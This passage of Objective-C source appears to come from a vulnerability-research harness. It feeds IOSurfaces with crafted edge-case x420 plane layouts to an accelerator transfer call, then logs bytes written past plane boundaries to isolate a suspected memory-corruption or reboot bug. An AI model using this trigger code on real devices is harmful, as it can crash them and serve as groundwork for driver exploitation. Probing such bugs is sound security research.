                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src4096x16) CFRelease(src4096x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_Sub32EdgeAndAlign) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            IOSurfaceRef src16384x2 = makeBgraSrc(16384, 2);
            struct KPSub32Case {
                const char *tag;
                int srcKind; // 0=16384x16, 1=16384x2
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPSub32Case s32Cases[6] = {
                { "s16384_w65764_h16",        0, 65764, 16,  65764,   0, 1052224, 2162688,  526112, 3211264 },
                { "s16384_w65776_h16",        0, 65776, 16,  65776,   0, 1052416, 2162688,  526208, 3211264 },
                { "s16384_w65788_h16",        0, 65788, 16,  65788,   0, 1052608, 2162688,  526304, 3211264 },
                { "s16384_w65792_b2w_o256",   0, 65792, 16, 131584, 256, 2113536, 2113792, 1064960, 3194880 },
                { "s16384_w65792_h2",         1, 65792,  2,  65792,   0,  131584,  262144,   65792,  458752 },
                { "s16384_w65664_b131584",    0, 65664, 16, 131584,   0, 2113536, 2113536, 1064960, 3178496 }
            };
            for (size_t ci = 0; ci < sizeof(s32Cases) / sizeof(s32Cases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", s32Cases[ci].tag]];
                IOSurfaceRef curSrc = (s32Cases[ci].srcKind == 1) ? src16384x2 : src16384x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", s32Cases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *sProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(s32Cases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(s32Cases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(s32Cases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(s32Cases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(s32Cases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(s32Cases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(s32Cases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(s32Cases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(s32Cases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(s32Cases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(s32Cases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(s32Cases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(s32Cases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef sSurf = IOSurfaceCreate((__bridge CFDictionaryRef)sProps);
                if (sSurf) {
                    size_t sSz = IOSurfaceGetAllocSize(sSurf);
                    size_t sPl = IOSurfaceGetPlaneCount(sSurf);
                    if (IOSurfaceLock(sSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(sSurf);
                        if (wb && sSz > 0) memset(wb, 0x11, sSz);
                        IOSurfaceUnlock(sSurf, 0, NULL);
                    }
                    kern_return_t sKr = (kern_return_t)0xe00002c7;
                    @try {
                        sKr = fTransfer(accel, curSrc, sSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; sKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(sSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(sSurf);
                        if (wb && sSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:sSz];
                            size_t p0End = s32Cases[ci].p0Off + s32Cases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < sSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = s32Cases[ci].p1Off + s32Cases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < sSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(sSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *sLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                       s32Cases[ci].tag, sSz, sPl, (unsigned)sKr,
                                       [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:sLine];
                    [report appendFormat:@"%@\n", sLine];
                    CFRelease(sSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", s32Cases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src16384x2) CFRelease(src16384x2);
        } else if (self.mode == KPRebootIsolationModeAutoX420_CapAndOffsetControl) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            IOSurfaceRef src16384x4 = makeBgraSrc(16384, 4);
            IOSurfaceRef src8192x16 = makeBgraSrc(8192, 16);
            struct KPCapCtrlCase {
                const char *tag;
                int srcKind; // 0=16384x16, 1=16384x4, 2=8192x16
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPCapCtrlCase ccCases[6] = {
                { "s16384_w65664_b131584_o0", 0, 65664, 16, 131584,  0, 2105344, 2113536, 1052672, 3178496 },
                { "s16384_w65760_b2w_o64",    0, 65760, 16, 131520, 64, 2104320, 2113600, 1052160, 3178496 },
                { "s16384_w65761_h16",        0, 65761, 16,  65762,  0, 1052192, 2162688,  526096, 3211264 },
                { "s16384_w65762_b2w",        0, 65762, 16, 131524,  0, 2104384, 2113536, 1052192, 3178496 },
                { "s16384_w65760_h4",         1, 65760,  4,  65760,  0,  263040,  524288,  131520,  786432 },
                { "s8192_w65760_h16",         2, 65760, 16,  65760,  0, 1052160, 2162688,  526080, 3211264 }
            };
            for (size_t ci = 0; ci < sizeof(ccCases) / sizeof(ccCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", ccCases[ci].tag]];
                IOSurfaceRef curSrc = (ccCases[ci].srcKind == 1) ? src16384x4 : ((ccCases[ci].srcKind == 2) ? src8192x16 : src16384x16);
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", ccCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *cProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(ccCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(ccCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(ccCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(ccCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(ccCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(ccCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(ccCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(ccCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(ccCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(ccCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(ccCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(ccCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(ccCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef cSurf = IOSurfaceCreate((__bridge CFDictionaryRef)cProps);
                if (cSurf) {
                    size_t cSz = IOSurfaceGetAllocSize(cSurf);
                    size_t cPl = IOSurfaceGetPlaneCount(cSurf);
                    if (IOSurfaceLock(cSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(cSurf);
                        if (wb && cSz > 0) memset(wb, 0x11, cSz);
                        IOSurfaceUnlock(cSurf, 0, NULL);
                    }
                    kern_return_t cKr = (kern_return_t)0xe00002c7;
                    @try {
                        cKr = fTransfer(accel, curSrc, cSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; cKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(cSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(cSurf);
                        if (wb && cSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:cSz];
                            size_t p0End = ccCases[ci].p0Off + ccCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < cSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = ccCases[ci].p1Off + ccCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < cSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(cSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *cLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                       ccCases[ci].tag, cSz, cPl, (unsigned)cKr,
                                       [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:cLine];
                    [report appendFormat:@"%@\n", cLine];
                    CFRelease(cSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", ccCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src16384x4) CFRelease(src16384x4);
            if (src8192x16) CFRelease(src8192x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_ByteEdgeAndOffAlign) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            IOSurfaceRef src16384x2 = makeBgraSrc(16384, 2);
            struct KPByteEdgeCase {
                const char *tag;
                int srcKind; // 0=16384x16, 1=16384x2
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPByteEdgeCase beCases[6] = {
                { "s16384_w65762_h16",            0, 65762, 16,  65762,   0, 1052192, 2162688,  526096, 3211264 },
                { "s16384_w65760_b2w",            0, 65760, 16, 131520,   0, 2104320, 2113536, 1052160, 3178496 },
                { "s16384_w65764_b2w",            0, 65764, 16, 131528,   0, 2104448, 2113536, 1052224, 3178496 },
                { "s16384_w65664_b131584_o256",   0, 65664, 16, 131584, 256, 2105344, 2113792, 1052672, 3194880 },
                { "s16384_w65664_b131584_o64",    0, 65664, 16, 131584,  64, 2105344, 2113600, 1052672, 3194880 },
                { "s16384_w65536_h2",             1, 65536,  2,  65536,   0,  131072,  262144,   65536,  458752 }
            };
            for (size_t ci = 0; ci < sizeof(beCases) / sizeof(beCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", beCases[ci].tag]];
                IOSurfaceRef curSrc = (beCases[ci].srcKind == 1) ? src16384x2 : src16384x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", beCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *bProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(beCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(beCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(beCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(beCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(beCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(beCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(beCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(beCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(beCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(beCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(beCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(beCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(beCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef bSurf = IOSurfaceCreate((__bridge CFDictionaryRef)bProps);
                if (bSurf) {
                    size_t bSz = IOSurfaceGetAllocSize(bSurf);
                    size_t bPl = IOSurfaceGetPlaneCount(bSurf);
                    if (IOSurfaceLock(bSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(bSurf);
                        if (wb && bSz > 0) memset(wb, 0x11, bSz);
                        IOSurfaceUnlock(bSurf, 0, NULL);
                    }
                    kern_return_t bKr = (kern_return_t)0xe00002c7;
                    @try {
                        bKr = fTransfer(accel, curSrc, bSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; bKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(bSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(bSurf);
                        if (wb && bSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:bSz];
                            size_t p0End = beCases[ci].p0Off + beCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < bSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = beCases[ci].p1Off + beCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < bSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(bSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *bLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                       beCases[ci].tag, bSz, bPl, (unsigned)bKr,
                                       [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:bLine];
                    [report appendFormat:@"%@\n", bLine];
                    CFRelease(bSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", beCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src16384x2) CFRelease(src16384x2);
        } else if (self.mode == KPRebootIsolationModeAutoX420_BprAndAlignEdge) {
            NSDictionary *srcProps = @{
                (__bridge NSString *)kIOSurfaceWidth: @16384,
                (__bridge NSString *)kIOSurfaceHeight: @16,
                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
            };
            IOSurfaceRef src16384x16 = IOSurfaceCreate((__bridge CFDictionaryRef)srcProps);
            if (src16384x16 && IOSurfaceLock(src16384x16, 0, NULL) == KERN_SUCCESS) {
                void *sb = IOSurfaceGetBaseAddress(src16384x16);
                size_t sSz = IOSurfaceGetAllocSize(src16384x16);
                if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                IOSurfaceUnlock(src16384x16, 0, NULL);
            }
            struct KPBprAlignCase {
                const char *tag;
                NSInteger width;
                NSInteger height;
                size_t bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPBprAlignCase baCases[6] = {
                { "s16384_w65762_b65764",      65762, 16,  65764,   0, 1052224, 2162688,  526112, 3211264 },
                { "s16384_w65762_b98304",      65762, 16,  98304,   0, 1572864, 2162688,  786432, 3211264 },
                { "s16384_w65763_b2w",         65763, 16, 131526,   0, 2104416, 2113536, 1052208, 3178496 },
                { "s16384_w65764_b2w_o64",     65764, 16, 131528,  64, 2104448, 2113600, 1052224, 3178496 },
                { "s16384_w65760_b2w_o256",    65760, 16, 131520, 256, 2104320, 2113792, 1052160, 3178496 },
                { "s16384_w65760_b131584_o64", 65760, 16, 131584,  64, 2105344, 2113600, 1052672, 3194880 }
            };
            for (size_t ci = 0; ci < sizeof(baCases) / sizeof(baCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", baCases[ci].tag]];
                if (!src16384x16) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", baCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *aProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(baCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(baCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(baCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(baCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(baCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(baCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(baCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(baCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(baCases[ci].width / 2), (__bridge NSString *)kIOSurfacePlaneHeight: @(baCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(baCases[ci].bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(baCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(baCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef aSurf = IOSurfaceCreate((__bridge CFDictionaryRef)aProps);
                if (aSurf) {
                    size_t aSz = IOSurfaceGetAllocSize(aSurf);
                    size_t aPl = IOSurfaceGetPlaneCount(aSurf);
                    if (IOSurfaceLock(aSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(aSurf);
                        if (wb && aSz > 0) memset(wb, 0x11, aSz);
                        IOSurfaceUnlock(aSurf, 0, NULL);
                    }
                    kern_return_t aKr = (kern_return_t)0xe00002c7;
                    @try {
                        aKr = fTransfer(accel, src16384x16, aSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; aKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(aSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(aSurf);
                        if (wb && aSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:aSz];
                            size_t p0End = baCases[ci].p0Off + baCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < aSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = baCases[ci].p1Off + baCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < aSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(aSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *aLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                       baCases[ci].tag, aSz, aPl, (unsigned)aKr,
                                       [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:aLine];
                    [report appendFormat:@"%@\n", aLine];
                    CFRelease(aSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", baCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src16384x16) CFRelease(src16384x16);
        } else if (self.mode == KPRebootIsolationModeAutoX420_Width65764ScaleAndStep) {
            IOSurfaceRef (^makeBgraSrc)(NSInteger, NSInteger) = ^IOSurfaceRef(NSInteger w, NSInteger h) {
                NSDictionary *props = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(w),
                    (__bridge NSString *)kIOSurfaceHeight: @(h),
                    (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                };
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (s && IOSurfaceLock(s, 0, NULL) == KERN_SUCCESS) {
                    void *sb = IOSurfaceGetBaseAddress(s);
                    size_t sSz = IOSurfaceGetAllocSize(s);
                    if (sb && sSz > 0) memset(sb, 0x5a, sSz);
                    IOSurfaceUnlock(s, 0, NULL);
                }
                return s;
            };
            IOSurfaceRef src32768x16 = makeBgraSrc(32768, 16);
            IOSurfaceRef src16384x16 = makeBgraSrc(16384, 16);
            struct KPScaleStepCase {
                const char *tag;
                int srcKind; // 0=16384x16, 1=32768x16
                NSInteger width;
                NSInteger height;
                NSInteger p1Width;
                size_t p0Bpr;
                size_t p1Bpr;
                size_t p0Off;
                size_t p0Sz;
                size_t p1Off;
                size_t p1Sz;
                size_t allocSz;
            };
            static const struct KPScaleStepCase ssCases[6] = {
                { "s32768_w65536_b65536",     1, 65536, 16, 32768,  65536,  65536,  0, 1048576, 2162688,  524288, 3211264 },
                { "s32768_w65764_b65792",     1, 65764, 16, 32882,  65792,  65792,  0, 1052672, 2162688,  526336, 3211264 },
                { "s16384_w65763_b131528",    0, 65763, 16, 32881, 131528, 131528,  0, 2104448, 2113536, 1052224, 3178496 },
                { "s16384_w65764_b131584_o64",0, 65764, 16, 32882, 131584, 131584, 64, 2105344, 2113600, 1052672, 3194880 },
                { "s16384_w65768_b65768",     0, 65768, 16, 32884,  65768,  65768,  0, 1052288, 2162688,  526144, 3211264 },
                { "s16384_w65796_b65796",     0, 65796, 16, 32898,  65796,  65796,  0, 1052736, 2162688,  526368, 3211264 }
            };
            for (size_t ci = 0; ci < sizeof(ssCases) / sizeof(ssCases[0]); ci++) {
                [KPLog.shared setBreadcrumb:[NSString stringWithFormat:@"iosa:%s", ssCases[ci].tag]];
                IOSurfaceRef curSrc = (ssCases[ci].srcKind == 1) ? src32768x16 : src16384x16;
                if (!curSrc) {
                    NSString *skipLine = [NSString stringWithFormat:@"  iosa:%s -> nil_src", ssCases[ci].tag];
                    [KPLog.shared append:skipLine];
                    [report appendFormat:@"%@\n", skipLine];
                    continue;
                }
                NSDictionary *sProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @(ssCases[ci].width),
                    (__bridge NSString *)kIOSurfaceHeight: @(ssCases[ci].height),
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @(ssCases[ci].allocSz),
                    (__bridge NSString *)kIOSurfacePlaneInfo: @[
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(ssCases[ci].width), (__bridge NSString *)kIOSurfacePlaneHeight: @(ssCases[ci].height), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(ssCases[ci].p0Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(ssCases[ci].p0Off), (__bridge NSString *)kIOSurfacePlaneSize: @(ssCases[ci].p0Sz) },
                        @{ (__bridge NSString *)kIOSurfacePlaneWidth: @(ssCases[ci].p1Width), (__bridge NSString *)kIOSurfacePlaneHeight: @(ssCases[ci].height / 2), (__bridge NSString *)kIOSurfacePlaneBytesPerRow: @(ssCases[ci].p1Bpr), (__bridge NSString *)kIOSurfacePlaneOffset: @(ssCases[ci].p1Off), (__bridge NSString *)kIOSurfacePlaneSize: @(ssCases[ci].p1Sz) }
                    ]
                };
                IOSurfaceRef sSurf = IOSurfaceCreate((__bridge CFDictionaryRef)sProps);
                if (sSurf) {
                    size_t sSz = IOSurfaceGetAllocSize(sSurf);
                    size_t sPl = IOSurfaceGetPlaneCount(sSurf);
                    if (IOSurfaceLock(sSurf, 0, NULL) == KERN_SUCCESS) {
                        void *wb = IOSurfaceGetBaseAddress(sSurf);
                        if (wb && sSz > 0) memset(wb, 0x11, sSz);
                        IOSurfaceUnlock(sSurf, 0, NULL);
                    }
                    kern_return_t sKr = (kern_return_t)0xe00002c7;
                    @try {
                        sKr = fTransfer(accel, curSrc, sSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; sKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(sSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(sSurf);
                        if (wb && sSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:sSz];
                            size_t p0End = ssCases[ci].p0Off + ssCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < sSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = ssCases[ci].p1Off + ssCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < sSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(sSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *sLine = [NSString stringWithFormat:@"  iosa:%s sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                       ssCases[ci].tag, sSz, sPl, (unsigned)sKr,
                                       [runs componentsJoinedByString:@","], p0Tail, p1Tail];
